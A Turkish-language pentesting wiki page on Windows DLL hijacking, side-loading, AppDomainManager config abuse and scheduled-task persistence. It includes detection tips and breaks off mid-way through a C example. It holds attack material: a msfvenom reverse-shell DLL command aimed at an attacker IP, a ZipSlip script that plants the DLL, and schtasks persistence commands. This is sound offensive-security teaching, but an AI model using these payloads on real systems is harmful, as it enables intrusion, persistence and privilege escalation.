# <span class="translation-source-anchor" id="dll-hijacking"></span>DLL Ele Geçirme

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Temel Bilgiler

DLL ele geçirme, güvenilir bir uygulamanın kötü amaçlı bir DLL yüklemesini sağlamayı içerir. Bu terim, **DLL Sahteciliği, Enjeksiyonu ve Yan Yüklemesi** gibi çeşitli taktikleri kapsar. Başlıca kod yürütmek ve kalıcılık sağlamak için, daha nadiren de ayrıcalıkları yükseltmek için kullanılır. Burada ayrıcalık yükseltmeye odaklanılsa da ele geçirme yöntemi, hedeflerden bağımsız olarak aynıdır.

### <span class="translation-source-anchor" id="common-techniques"></span>Yaygın Teknikler

DLL ele geçirme için çeşitli yöntemler kullanılır; her birinin etkililiği uygulamanın DLL yükleme stratejisine bağlıdır:<sup>[[4]](#references)</sup>

1. **DLL Değiştirme**: Orijinal DLL'nin işlevselliğini korumak için isteğe bağlı olarak DLL vekilleme kullanıp gerçek bir DLL'yi kötü amaçlı olanla değiştirme.
2. **DLL Arama Sırası Ele Geçirme**: Uygulamanın arama düzeninden yararlanarak kötü amaçlı DLL'yi meşru DLL'den önce gelen bir arama yoluna yerleştirme.
3. **Hayalet DLL Ele Geçirme**: Uygulamanın, gerekli olduğunu sandığı ancak gerçekte var olmayan bir DLL'yi yüklemesi için kötü amaçlı bir DLL oluşturma.
4. **DLL Yönlendirme**: Uygulamayı kötü amaçlı DLL'ye yönlendirmek için `%PATH%` gibi arama parametrelerini veya `.exe.manifest` / `.exe.local` dosyalarını değiştirme.
5. **WinSxS DLL Değiştirme**: Meşru DLL'yi WinSxS dizinindeki kötü amaçlı bir benzeriyle değiştirme; bu yöntem çoğunlukla DLL'nin yan yüklenmesiyle ilişkilendirilir.
6. **Göreli Yol DLL Ele Geçirme**: Kötü amaçlı DLL'yi kopyalanan uygulamayla birlikte, kullanıcının denetimindeki bir dizine yerleştirme; bu, İkili Vekil Yürütme tekniklerine benzer.

Bir uygulama ayrıca **kendi DLL yükleyicisini** de kullanabilir. Ayrıcalıklı bir işlem, `Libraries` veya `Plugins` gibi bir alt dizini listeleyip seçilen DLL'yi bir yardımcı programa iletebilir; bunu normal Windows DLL arama sırasından bağımsız olarak yapar. Başka bir hesap bu belirli dizinde dosya oluşturabiliyorsa bunu inceleme için bir ipucu olarak değerlendirin: işlem kimliğini, dizinin geçerli ACL'sini, dosya seçme kuralını ve erişilebilir bir yükleme işlemini doğrulayın. Bir yürütülebilir dosyanın yanındaki yazılabilir bir dizin, işlemin DLL'leri o dizinden yüklediğini kanıtlamaz.

{{#ref}}
windows-cpython-build-landmark-sys-path-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="post-installation-pe-import-grafting"></span>Kurulum sonrası PE içe aktarma ekleme

Klasik yan yüklemede güvenilir PE değiştirilmeden kalır ve DLL ad çözümlemesi ele geçirilir. **İçe aktarma ekleme** ise güvenilir programın önceden yüklediği bir PE'yi değiştirir. Saldırgan, saldırganın denetimindeki bir DLL için içe aktarma tanımlayıcısı ve ilişkili arama/IAT girdileri ekler. Windows bu bağımlılığı özyinelemeli olarak çözümlerken eklenen DLL'yi belleğe eşler ve başlangıç kodunu aksi hâlde meşru olan işlemin içinde çalıştırır. Bu, diskteki bir PE'nin değiştirilmesidir; canlı bir IAT işlev işaretçisinin çalışma zamanında bir kancayla değiştirilmesiyle aynı işlem değildir.<sup>[[31]](#references)[[32]](#references)</sup>

Değiştirilen PE, kullanıcının veya Görev Zamanlayıcı'nın başlattığı yürütülebilir dosya yerine ara bir üretici DLL'si olabilir. Yeniden kullanılabilir bir zincir şöyledir:<sup>[[32]](#references)</sup>

1. Meşru yürütülebilir dosyayı ve bağımlılıklarını saldırganın denetimindeki bir dizine kopyalayın.
2. Kötücül DLL'e başvuracak şekilde bir bağımlılığın içe aktarma yapılarını değiştirin; bunu yaparken bağımlılığın beklenen dışa aktarımlarını ve normal davranışını koruyun.
3. Meşru yürütülebilir dosyayı başlatacak bir otomatik çalıştırma veya zamanlanmış görev yapılandırın. Yükleyici, değiştirilmiş bağımlılığı ve ardından yeni içe aktarılan DLL'i eşler. Görev numaralandırma hakkında bilgi için [Autoruns ile Ayrıcalık Yükseltme](../privilege-escalation-with-autorun-binaries.md#scheduled-tasks) bölümüne bakın.
4. Maliyetli işleri `DllMain` dışında tutun; gözlemlenen yükleyici bir çalışan iş parçacığı oluşturup aşamalı şifre çözme işlemini burada sürdürdü.

Bu durum, satıcı paketinin temiz olduğu ve içe aktarma değişikliğinin kurulumdan sonra yapıldığı, satıcı tarafındaki bir tedarik zinciri ihlalinden farklıdır. Yalnızca ana EXE'yi değil, aşamalandırma dizinindeki tüm modülleri inceleyin: bağımlılıkların içe aktarma listelerini ve karmalarını temiz bir kurulumla karşılaştırın, imzaları doğrulayın ve `C:\ProgramData` gibi beklenmedik, yazılabilir konumlardan başlatılan satıcı ikililerini araştırın. Böyle bir dizindeki kopyalanmış bir kilitlenme raporlayıcısına veya güncelleyiciye işaret eden zamanlanmış görev, özellikle yararlı bir inceleme başlangıç noktasıdır.<sup>[[32]](#references)</sup>


### <span class="translation-source-anchor" id="appdomainmanager-hijacking-execonfig--attacker-assembly"></span>AppDomainManager ele geçirme (`<exe>.config` + saldırgan derlemesi)

Klasik DLL yan yüklemesi, güvenilir bir **.NET Framework** sürecinin saldırgan kodunu yüklemesini sağlamanın tek yolu değildir. Hedef yürütülebilir dosya **yönetilen** bir uygulamaysa CLR, yürütülebilir dosyanın adını taşıyan bir **uygulama yapılandırma dosyasına** da bakar (örneğin `Setup.exe.config`). Bu dosya özel bir **AppDomainManager** tanımlayabilir. Yapılandırma, EXE'nin yanına yerleştirilmiş ve saldırganın denetimindeki bir derlemeyi gösteriyorsa CLR, bu derlemeyi **uygulamanın normal kod yolu başlamadan önce** yükler ve güvenilir sürecin içinde çalıştırır.<sup>[[24]](#references)</sup>

Microsoft'un .NET Framework yapılandırma şemasına göre özel yöneticinin kullanılabilmesi için hem `<appDomainManagerAssembly>` hem de `<appDomainManagerType>` bulunmalıdır.<sup>[[16]](#references)[[17]](#references)</sup>

Asgari yapılandırma:

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="EvilMgr, Version=1.0.0.0, Culture=neutral, PublicKeyToken=null" />
    <appDomainManagerType value="EvilMgr.Loader" />
  </runtime>
</configuration>
```

Asgari yönetici:

```csharp
using System; using System.Runtime.InteropServices;
public sealed class Loader : AppDomainManager {
  [DllImport("user32.dll")] static extern int MessageBox(IntPtr h, string t, string c, int m);
  public override void InitializeNewDomain(AppDomainSetup appDomainInfo) {
    MessageBox(IntPtr.Zero, "Loaded inside trusted .NET host", "AppDomain hijack", 0);
  }
}
```

Uygulamaya yönelik notlar:
- Bu teknik, **.NET Framework'e özgü** bir taktiktir. Win32 DLL arama sırasına değil, CLR yapılandırma ayrıştırmasına dayanır.
- Ana makine gerçekten **yönetilen bir EXE** olmalıdır. Hızlı inceleme için `sigcheck -m target.exe` veya `corflags target.exe` komutlarını kullanın ya da PE meta verilerinde **CLR Çalışma Zamanı Üst Bilgisini** arayın.
- Yapılandırma dosyasının adı yürütülebilir dosyanın adıyla tam olarak eşleşmelidir (`<binary>.config`) ve dosya genellikle **EXE'nin yanında** bulunur.
- Bu yöntem, **Microsoft/satıcı imzalı ikililerle** kullanışlıdır; çünkü güvenilir EXE değiştirilmeden kalırken kötücül yönetilen derleme aynı süreçte çalışır.
- Yazılabilir bir yükleyici/güncelleme dizinine zaten erişiminiz varsa, AppDomainManager ele geçirme **ilk aşama** olarak kullanılabilir; sonraki aşamalarda klasik DLL yan yüklemesi veya yansıtmalı yükleme yapılabilir.

### <span class="translation-source-anchor" id="signed-appdomainmanager-type-as-a-configuration-file-gadget"></span>Yapılandırma dosyası düzeneği olarak imzalı AppDomainManager türü

Yukarıdaki olağan AppDomainManager yapılandırma ele geçirme yöntemi, saldırganın derlemesini hedef gösterir. .NET Framework'teki farklı bir yol, ana makinenin yanında aşamalandırılmış veya başka şekilde çözümlenebilir olan ve saldırganın denetimindeki yan dosya verilerini okuyan bir yönetici türü içeren **imzalı bir derleme** kullanır. Saldırganın, yönetilen ana makinenin bitişiğindeki `.exe.config` dosyasını ve ikincil dosyaları denetleyebilmesi yine gerekir; seçilen derlemenin imzalı olması, yapılandırma girdisini güvenli kılmaz. Yapılandırma mekanizması, yerleşik AppDomainManager davranışıdır; aşağıda açıklanan imzalı tür zincirlemesi ise NetamLoader analizinde gözlemlenmiştir.<sup>[[16]](#references)[[17]](#references)[[35]](#references)</sup>

Bu zincirde yapılandırma, `Microsoft.HostIntegration.Connectors` içinden `Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration` seçer. Başlatma sırasında uygulama dizininde `fabric.config` aranır. Bir `customType` girdisi `System.Resources.ResXResourceSet` sınıfını belirtir ve kurucu bağımsız değişkeni olarak `Resources.resx` değerini sağlayarak, saldırganın hazırladığı bir yönetici DLL'sini dağıtmadan kaynak ayrıştırıcısına ulaşır. Bunun için AppFabric ile ilgili imzalı derlemenin ve adı belirtilen çerçeve sınıflarının hedefte çözümlenmesi gerekir; bu, tüm yönetilen EXE'ler için geçerli olan evrensel bir özellik değildir.<sup>[[35]](#references)</sup> Yapılandırılmış bir AppDomainManager ayrıca tam güvenli bir uygulama gerektirir; aksi takdirde CLR `TypeLoadException` hatası verir.<sup>[[16]](#references)[[17]](#references)</sup>

```xml
<!-- in <host>.exe.config -->
<configuration>
  <runtime>
    <appDomainManagerType value="Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration" />
    <appDomainManagerAssembly value="Microsoft.HostIntegration.Connectors, Version=1.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35" />
  </runtime>
</configuration>
```

```xml
<!-- adjacent fabric.config -->
<section name="foo">
  <customType className="System.Resources.ResXResourceSet, System.Windows.Forms, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089(Resources.resx)" />
</section>
```

`Resources.resx` içeriği yalnızca bir veri dosyası değildir; serileştirmeden çıkarma işleminin hedefidir; bkz. [RESX'ten BinaryFormatter ve XAML'e](../../../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md#resx-resource-parsing-to-binaryformatter-and-xaml). Bildirilen aşamada XAML yükleyicisi, AES anahtarını **küçük harfe dönüştürülmüş tam ana makine komut satırının** SHA-256 özetinden türetiyor ve çözümlenen blob'un ilk 16 baytını IV olarak kullanıyordu. Bu nedenle dosyaların farklı bir komut satırıyla yeniden oynatılması, sonraki XAML yüklenmeden önce şifre çözme işleminin başarısız olmasına yol açar.<sup>[[35]](#references)</sup>

### <span class="translation-source-anchor" id="appdomainmanager-as-a-downloader--scheduled-task-bootstrap"></span>İndirici ve zamanlanmış görev başlatıcısı olarak AppDomainManager

Uygulamada görülen bir saldırı örüntüsü, güvenilir yönetilen EXE'yi hem kötü amaçlı bir `*.config` dosyasıyla hem de yalnızca **küçük bir başlatıcı** görevi gören kötü amaçlı bir AppDomainManager DLL'siyle eşleştirmektir:<sup>[[25]](#references)</sup>

1. Kullanıcı, imzalı bir .NET yükleyicisini veya güncelleyicisini `%USERPROFILE%\Downloads` gibi inandırıcı bir konumdan başlatır.
2. Yanındaki yapılandırma dosyası, CLR'nin saldırganın derlemesini meşru uygulama mantığı başlamadan **önce** yüklemesine neden olur.
3. Kötü amaçlı yönetici bir **yol denetimi** yapar (örneğin, yalnızca ana makine EXE'si `Downloads` konumundan çalışıyorsa devam eder ve ikinci aşamanın yalnızca `%LOCALAPPDATA%` konumundan çalışmasına izin verir).
4. Denetim başarılı olursa gerçek yükü `%LOCALAPPDATA%\PerfWatson2.exe` gibi kullanıcının yazabildiği bir konuma indirir ve zamanlanmış görev oluşturarak kalıcılık sağlar.

Bu varyant neden önemlidir:
- İmzalı ana makine EXE'si değiştirilmeden kalır; bu nedenle yalnızca ana ikilinin karmasını denetleyen ilk inceleme, ihlali gözden kaçırabilir.
- Basit **yol tabanlı analizden kaçınma** yaygındır: ZIP/EXE/DLL üçlüsünü Masaüstü'ne, Temp'e veya sanal alan yoluna taşımak zinciri kasıtlı olarak bozabilir.
- İlk aşamadaki AppDomainManager DLL'si küçük ve dikkat çekmeyecek şekilde kalabilir; gerçek implant daha sonra indirilir.

Bu örüntüde sık görülen en basit kalıcılık örneği:

```cmd
schtasks /create /tn "GoogleUpdaterTaskSystem140.0.7272.0" /sc onlogon /tr "%LOCALAPPDATA%\PerfWatson2.exe" /rl highest /f
```

Notes:
- ` /rl highest`, bu kullanıcı/oturum için **kullanılabilir en yüksek** düzey anlamına gelir; tek başına SYSTEM düzeyine yükseltmeyi garanti etmez.
- Bu teknik, operatörler ikisini sıklıkla birlikte zincirlese de klasik eksik DLL arama sırası ele geçirmesinden ziyade **.NET yapılandırmasının kötüye kullanılması yoluyla yürütme/kalıcılık** olarak sınıflandırılmaya daha uygundur.

Tespit için incelenebilecek noktalar:
- **ZIP'ten çıkarma yolları**, `Downloads`, `%TEMP%` veya kullanıcının yazabildiği diğer klasörlerden başlatılan ve yanında **bulunan** bir `<exe>.config` içeren imzalı .NET yürütülebilir dosyaları.
- Eylemi `%LOCALAPPDATA%`, `%APPDATA%` veya `Downloads` klasörüne yönelen ve adları tarayıcı ya da tedarikçi güncelleyicilerini taklit eden yeni zamanlanmış görevler.
- Kısa süre çalışan, yönetilen önyükleyici süreçleri başka bir EXE'yi hemen indirip ardından `schtasks.exe`'yi başlatır.
- Yürütülebilir dosyanın yolu beklenen kullanıcı profili diziniyle eşleşmediği sürece erken sonlanan örnekler.

### <span class="translation-source-anchor" id="hijacking-an-existing-scheduled-task-to-relaunch-the-sideload-chain"></span>Sideload zincirini yeniden başlatmak için mevcut bir zamanlanmış görevi ele geçirmek

Kalıcılık açısından yalnızca **yeni bir görev oluşturulmasını** aramayın. Bazı saldırı kümeleri, meşru bir yükleyicinin **normal bir güncelleme görevi** oluşturmasını bekler ve ardından mevcut adı, yazarı ve tetikleyiciyi savunma ekiplerine tanıdık gelecek şekilde bırakıp **görev eylemini yeniden yazar** .

Yeniden kullanılabilir iş akışı:
1. Meşru yazılımı yükleyin/çalıştırın ve normalde oluşturduğu görevi belirleyin.
2. Görev XML'ini dışa aktarın ve mevcut `<Exec><Command>` / `<Arguments>` değerlerini not edin.<sup>[[23]](#references)</sup>
3. Yalnızca eylemi değiştirerek görevin, kullanıcı tarafından yazılabilir bir hazırlama dizinindeki **güvenilir ana makine EXE'nizi** başlatmasını sağlayın; bu EXE de gerçek yükü DLL sideloading veya AppDomain yüklemesiyle yükler.
4. Belirgin yeni bir kalıcılık izi oluşturmak yerine aynı görev adını yeniden kaydedin.

```cmd
schtasks /query /tn "<TaskName>" /xml > task.xml
:: edit the <Exec><Command> and optional <Arguments> nodes
schtasks /create /tn "<TaskName>" /xml task.xml /f
```

Daha gizli olmasının nedeni:
- Görev adı hâlâ meşru görünebilir (örneğin, bir tedarikçi güncelleyicisi adı).
- Görevi **Görev Zamanlayıcı hizmeti** başlattığından, üst/ata süreç doğrulaması çoğu zaman `explorer.exe` yerine beklenen zamanlama zincirini görür.
- Yalnızca **yeni görev adlarını** arayan DFIR ekipleri, kaydı zaten var olan ancak eylemi artık `%LOCALAPPDATA%`, `%APPDATA%` veya saldırganın kontrolündeki başka bir yola yönelen bir görevi gözden kaçırabilir.

Hızlı araştırma ipuçları:
- `schtasks /query /fo LIST /v | findstr /i "TaskName Task To Run"`
- `Get-ScheduledTask | % { [pscustomobject]@{TaskName=$_.TaskName; TaskPath=$_.TaskPath; Exec=($_.Actions | % Execute)} }`
- `C:\Windows\System32\Tasks\*` XML'ini ve `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\*` meta verilerini temel değerlerle karşılaştırın.
- **Tedarikçi güncelleyicisine benzeyen bir görev** **kullanıcının yazabildiği dizinlerden** yürütüldüğünde veya yanında `*.config` dosyası bulunan bir .NET EXE başlattığında uyarı verin.

> [!TIP]
> HTML hazırlamayı, AES-CTR yapılandırmalarını ve .NET implantlarını DLL sideloading üzerine katmanlandıran adım adım bir zincir için aşağıdaki iş akışını inceleyin.

{{#ref}}
advanced-html-staged-dll-sideloading.md
{{#endref}}

### <span class="translation-source-anchor" id="binding-a-side-loaded-stage-to-the-service-command-line"></span>Sideload edilen bir aşamayı hizmet komut satırına bağlama

Sideload edilen bir DLL, beklenen ana makine EXE'si ve DLL adından fazlasını gerektirebilir. Mandiant, yükün şifresini çözmeyi bir komut satırı bağımsız değişkenine ve ana makine yürütülebilir dosyasının adına bağlayan bir yükleyici tanımladı.<sup>[[33]](#references)</sup> Daha sonraki, hizmet destekli bir zincirde kopyalanmış meşru bir ana makine, yanındaki `mscoree.dll`'yi yükledi; bu DLL `LockClrVersion`'ı dışa aktarıyor ve gömülü aşamasının şifresini ancak hizmet bağımsız değişkeninden ve ana makine yürütülebilir dosyasının temel adından bir AES-128 anahtarı türettikten sonra çözüyordu. Her girdi 16 bayta kesiliyor veya NUL baytlarıyla dolduruluyordu; bayt bazında anahtar `argument XOR embedded_key XOR executable_basename` şeklindeydi; ardından yük, dolgu kullanılmadan AES-CBC ile şifresi çözülüyordu. Ana makinenin adını değiştirmek veya beklenen bağımsız değişken olmadan başlatmak anahtarı değiştirir ve DLL yine de yüklense bile bu aşamanın şifresinin çözülmesini engeller. Bu varyantı yeniden üretirken veya analiz ederken komut satırı bağımsız değişkenini ve temel dosya adını aynen koruyun.<sup>[[34]](#references)</sup>

Bu, yeni bir DLL arama sırası kuralı ya da kendi başına bir ayrıcalık yükseltme yöntemi değil, olağan DLL yan yüklemesinin üzerine eklenen bir **payload kapısıdır**. Ortaya çıkan ayrıcalık düzeyini hizmetin güvenlik bağlamı belirler. [GitHub sorun/şüpheli dosya C2 iş akışı](../../../generic-methodologies-and-resources/github-issues-and-repository-files-c2.md), sonraki aktarım yöntemini ayrı olarak belgeliyor.<sup>[[34]](#references)</sup>

## <span class="translation-source-anchor" id="finding-missing-dlls"></span>Eksik DLL'leri bulma

Bir sistemdeki eksik DLL'leri bulmanın en yaygın yolu, sysinternals'ın [procmon](https://docs.microsoft.com/en-us/sysinternals/downloads/procmon) aracını çalıştırıp **şu** **iki filtreyi ayarlamaktır**:

![Yaygın Teknikler - Eksik DLL'leri bulma: Bir sistemdeki eksik DLL'leri bulmanın en yaygın yolu sysinternals'ın procmon aracını çalıştırıp şu iki filtreyi ayarlamaktır](<../../../images/image (961).png>)

![Yaygın Teknikler - Eksik DLL'leri bulma: Bir sistemdeki eksik DLL'leri bulmanın en yaygın yolu sysinternals'ın procmon aracını çalıştırıp şu iki filtreyi ayarlamaktır](<../../../images/image (230).png>)

ve yalnızca **Dosya Sistemi Etkinliğini** gösterin:

![Yaygın Teknikler - Eksik DLL'leri bulma: ve yalnızca Dosya Sistemi Etkinliğini gösterin](<../../../images/image (153).png>)

Genel olarak **eksik DLL'leri** arıyorsanız, bunu birkaç **saniye** çalışır durumda **bırakın** .\
Belirli bir yürütülebilir dosyanın içindeki **eksik DLL'yi** arıyorsanız, **"İşlem Adı" "içerir" `<exec name>`** gibi başka bir filtre ayarlayın, dosyayı çalıştırın ve olay yakalamayı durdurun.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="exploiting-missing-dlls"></span>Eksik DLL'lerden Yararlanma

Ayrıcalıkları yükseltmek için, ayrıcalıklı bir işlemin yazma izniniz olan bir konumdan yüklemeye çalıştığı bir **DLL arayın** . Bu, meşru DLL'yi içeren dizinden önce aranan bir dizini denetlediğinizde veya istenen DLL mevcut olmadığında ve aranan dizinlerden birine yazabildiğinizde gerçekleşebilir.

### <span class="translation-source-anchor" id="dll-search-order"></span>DLL Arama Sırası

[**Microsoft belgelerinin**](https://docs.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order#factors-that-affect-searching) **içinde** **DLL'lerin tam olarak nasıl yüklendiğini bulabilirsiniz.**

**Windows uygulamaları** , belirli bir sırayı izleyerek önceden tanımlanmış bir dizi **arama yolunu** kullanıp DLL'leri arar. DLL ele geçirme sorunu, zararlı bir DLL'nin bu dizinlerden birine stratejik olarak yerleştirilmesiyle ortaya çıkar; böylece gerçek DLL'den önce yüklenmesi sağlanır. Bunu önlemek için uygulamanın, ihtiyaç duyduğu DLL'lere başvururken mutlak yollar kullandığından emin olun.

**32 bit** sistemlerdeki DLL arama sırasını aşağıda görebilirsiniz:

1. Uygulamanın yüklendiği dizin.
2. Sistem dizini. Bu dizinin yolunu almak için [**GetSystemDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getsystemdirectorya) işlevini kullanın.(_C:\Windows\System32_)
3. 16 bitlik sistem dizini. Bu dizinin yolunu alan bir işlev yoktur, ancak dizin aranır. (_C:\Windows\System_)
4. Windows dizini. Bu dizinin yolunu almak için [**GetWindowsDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getwindowsdirectorya) işlevini kullanın.
   1. (_C:\Windows_)
5. Mevcut dizin.
6. PATH ortam değişkeninde listelenen dizinler. Bunun, **App Paths** kayıt defteri anahtarında belirtilen uygulama başına yolu içermediğini unutmayın. DLL arama yolu hesaplanırken **App Paths** anahtarı kullanılmaz.

Bu, **SafeDllSearchMode** etkin durumdayken kullanılan **varsayılan** arama sırasıdır. Devre dışı bırakıldığında mevcut dizin ikinci sıraya yükselir. Bu özelliği devre dışı bırakmak için **HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\Session Manager**\\**SafeDllSearchMode** kayıt defteri değerini oluşturup 0 olarak ayarlayın (varsayılan olarak etkindir).

[**LoadLibraryEx**](https://docs.microsoft.com/en-us/windows/desktop/api/LibLoaderAPI/nf-libloaderapi-loadlibraryexa) işlevi **LOAD_WITH_ALTERED_SEARCH_PATH** ile çağrılırsa arama, **LoadLibraryEx** tarafından yüklenen yürütülebilir modülün bulunduğu dizinde başlar.

Son olarak, bir DLL ad yerine mutlak yol belirtilerek yüklenebilir. Bu durumda Windows, DLL dosyasının kendisini yalnızca belirtilen yolda arar; ada göre istenen bağımlılıklar yine geçerli arama sırasını izler.

Arama sırasını değiştirmenin başka yolları da var, ancak onları burada açıklamayacağım.

### <span class="translation-source-anchor" id="chaining-an-arbitrary-file-write-into-a-missing-dll-hijack"></span>Rastgele dosya yazma işlemini eksik DLL korsanlığıyla zincirleme

**İlgili teknik:** [ayrıcalıklı düzeltme işlemlerine karşı oplock kontrollü bağlama noktası değiştirme](../kernel-race-condition-object-manager-slowdown.md#applied-chain-oplock-gated-mount-point-switch-against-privileged-remediation).

1. Sürecin yokladığı ancak bulamadığı DLL adlarını toplamak için **ProcMon** filtrelerini kullanın (`Process Name` = hedef EXE, `Path` şu ifadeyle bitiyor: `.dll`, `Result` = `NAME NOT FOUND`).<sup>[[14]](#references)</sup>
2. İkili dosya bir **zamanlamaya/hizmete** bağlı çalışıyorsa, bu adlardan birini taşıyan DLL'yi **uygulama dizinine** (arama sırasındaki 1. konum) bırakmak, DLL'nin bir sonraki çalıştırmada yüklenmesini sağlar. Bir .NET tarayıcı örneğinde süreç, gerçek kopyayı `C:\Program Files\dotnet\fxr\...` konumundan yüklemeden önce `C:\samples\app\` içinde `hostfxr.dll` dosyasını arıyordu.
3. Herhangi bir dışa aktarma içeren bir yük DLL'si oluşturun (ör. ters kabuk): `msfvenom -p windows/x64/shell_reverse_tcp LHOST=<attacker_ip> LPORT=443 -f dll -o hostfxr.dll`.
4. Elinizdeki ilkel yöntem **ZipSlip tarzı rastgele yazma** ise, DLL'nin uygulama klasörüne düşmesini sağlayacak şekilde çıkarma dizininin dışına çıkan bir ZIP girdisi hazırlayın:

```python
import zipfile
with zipfile.ZipFile("slip-shell.zip", "w") as z:
    z.writestr("../app/hostfxr.dll", open("hostfxr.dll","rb").read())
```

5. Arşivi izlenen gelen kutusuna/paylaşıma bırakın; zamanlanmış görev süreci yeniden başlattığında kötü amaçlı DLL yüklenir ve kodunuz hizmet hesabı olarak çalıştırılır.

### <span class="translation-source-anchor" id="configuration-driven-placement-into-a-dll-side-load-directory"></span>Yapılandırma aracılığıyla DLL yan yükleme dizinine yerleştirme

Uzaktan alınan bir **varlık yapılandırması**, yalnızca yürütülebilir güncelleme bildirimi değil, istemcinin indirilen dosyaları nereye kaydedeceğini de belirleyebilir. 16.10'dan önceki etkilenen Windows Sogou Input Method sürümlerinde `SGTool.exe --appid=scdreg -update`, markalı sözlük simgesi yapılandırmasını HTTP üzerinden alıyordu. Yanıt, anahtarı ve IV'si `SGTool.exe` içine gömülü olan AES-256-CBC'yi kullanıyordu; dolayısıyla şifreleme, sunucunun kimliğini doğrulamıyordu. DNS çözümlemesini veya HTTP yanıtını denetleyen bir saldırgan, değiştirilmiş bir şifreli yapılandırma sunabilirdi. İndirme URL'leri, bunlara karşılık gelen `md5` değerleri ve `icon` hedef alanları birlikte değiştirilebilirdi; sağlama toplamı, dosyaların sağlayıcıdan geldiğini değil, saldırganın seçtiği dosyaları doğruluyordu.<sup>[[36]](#references)</sup>

**Yapılandırma alanı → kaydedilen dosya → çalıştırma tetikleyicisi** zincirinin izini sürün. Bu durumda sahte simge girdileri, imzalı bir yürütülebilir dosyayı `\SogouInput\Components\SogouComMgr.exe` olarak, bir DLL'yi ise `\SogouInput\Components\libcef.dll` olarak kaydetti. Daha sonra yapılan bir bileşen yüklemesi veya yüklemenin başlattığı ikame yönetici, bitişiğindeki DLL’yi yükledi. Alternatif olarak, meşru yönetici `-invoke BizCenterComBundle BizCenterCom` işlemini yürütürken, sürümlendirilmiş bir `\Components\biz_center\<version_number>\` dizinindeki hazırlanan yardımcı yürütülebilir dosyayı başlatabilirdi; yardımcı dosya da yanındaki DLL’yi yan yükledi. Bu yollar aynı anda kullanılamaz: ilki, ikincisi için gereken yöneticiyi değiştirir. Her ikisi de uygulamayı aksatabilir ve yeni bir bileşen sürümü, hazırlanan sürümlendirilmiş dizini devre dışı bırakabilir. Yürütme, bileşenin bağlamında gerçekleşir; kendiliğinden yükseltilmiş ayrıcalıklar sağlamaz. Kimlik doğrulaması gerektirmeyen ilgili meta veri/sağlama toplamı sınırı için bkz. [otomatik güncelleyici kaçırma](../abusing-auto-updaters-and-ipc.md#2-hijacking-the-update-channel-to-run-code-as-system).<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="forcing-sideloading-via-rtl_user_process_parametersdllpath"></span>RTL_USER_PROCESS_PARAMETERS.DllPath aracılığıyla yan yüklemeyi zorlama

Yeni oluşturulan bir sürecin DLL arama yolunu belirleyici biçimde etkilemenin gelişmiş bir yolu, süreci ntdll’nin yerel API’leriyle oluştururken RTL_USER_PROCESS_PARAMETERS içindeki DllPath alanını ayarlamaktır. Buraya saldırganın denetimindeki bir dizini belirterek, içe aktarılan bir DLL’yi ada göre çözen (mutlak yol kullanmayan ve güvenli yükleme bayraklarından yararlanmayan) hedef süreç, o dizindeki kötü amaçlı DLL’yi yüklemeye zorlanabilir.

Temel fikir
- RtlCreateProcessParametersEx ile süreç parametrelerini oluşturun ve denetiminizdeki klasörü (ör. bırakıcı/açıcı dosyanızın bulunduğu dizini) gösteren özel bir DllPath sağlayın.
- Süreci RtlCreateUserProcess ile oluşturun. Hedef ikili dosya bir DLL’yi ada göre çözdüğünde, yükleyici çözümleme sırasında bu sağlanan DllPath’e başvurur; böylece kötü amaçlı DLL hedef EXE ile aynı dizinde olmasa bile güvenilir yan yükleme sağlanır.

Notes/limitations
- Bu, oluşturulmakta olan alt süreci etkiler; yalnızca geçerli süreci etkileyen SetDllDirectory’den farklıdır.
- Hedef, bir DLL’yi ada göre içe aktarmalı veya LoadLibrary ile yüklemelidir (mutlak yol kullanmamalı ve LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories kullanmamalıdır).
- KnownDLLs ve sabit kodlanmış mutlak yollar kaçırılamaz. İletilen dışa aktarımlar ve SxS öncelik sırasını değiştirebilir.

Minimal C örneği (ntdll, geniş karakter dizeleri, basitleştirilmiş hata işleme):

<details>
<summary>Tam C örneği: RTL_USER_PROCESS_PARAMETERS.DllPath aracılığıyla DLL yan yüklemeyi zorlama</summary>

```c
#include <windows.h>
#include <winternl.h>
#pragma comment(lib, "ntdll.lib")

// Prototype (not in winternl.h in older SDKs)
typedef NTSTATUS (NTAPI *RtlCreateProcessParametersEx_t)(
    PRTL_USER_PROCESS_PARAMETERS *pProcessParameters,
    PUNICODE_STRING ImagePathName,
    PUNICODE_STRING DllPath,
    PUNICODE_STRING CurrentDirectory,
    PUNICODE_STRING CommandLine,
    PVOID Environment,
    PUNICODE_STRING WindowTitle,
    PUNICODE_STRING DesktopInfo,
    PUNICODE_STRING ShellInfo,
    PUNICODE_STRING RuntimeData,
    ULONG Flags
);

typedef NTSTATUS (NTAPI *RtlCreateUserProcess_t)(
    PUNICODE_STRING NtImagePathName,
    ULONG Attributes,
    PRTL_USER_PROCESS_PARAMETERS ProcessParameters,
    PSECURITY_DESCRIPTOR ProcessSecurityDescriptor,
    PSECURITY_DESCRIPTOR ThreadSecurityDescriptor,
    HANDLE ParentProcess,
    BOOLEAN InheritHandles,
    HANDLE DebugPort,
    HANDLE ExceptionPort,
    PRTL_USER_PROCESS_INFORMATION ProcessInformation
);

static void DirFromModule(HMODULE h, wchar_t *out, DWORD cch) {
    DWORD n = GetModuleFileNameW(h, out, cch);
    for (DWORD i=n; i>0; --i) if (out[i-1] == L'\\') { out[i-1] = 0; break; }
}

int wmain(void) {
    // Target Microsoft-signed, DLL-hijackable binary (example)
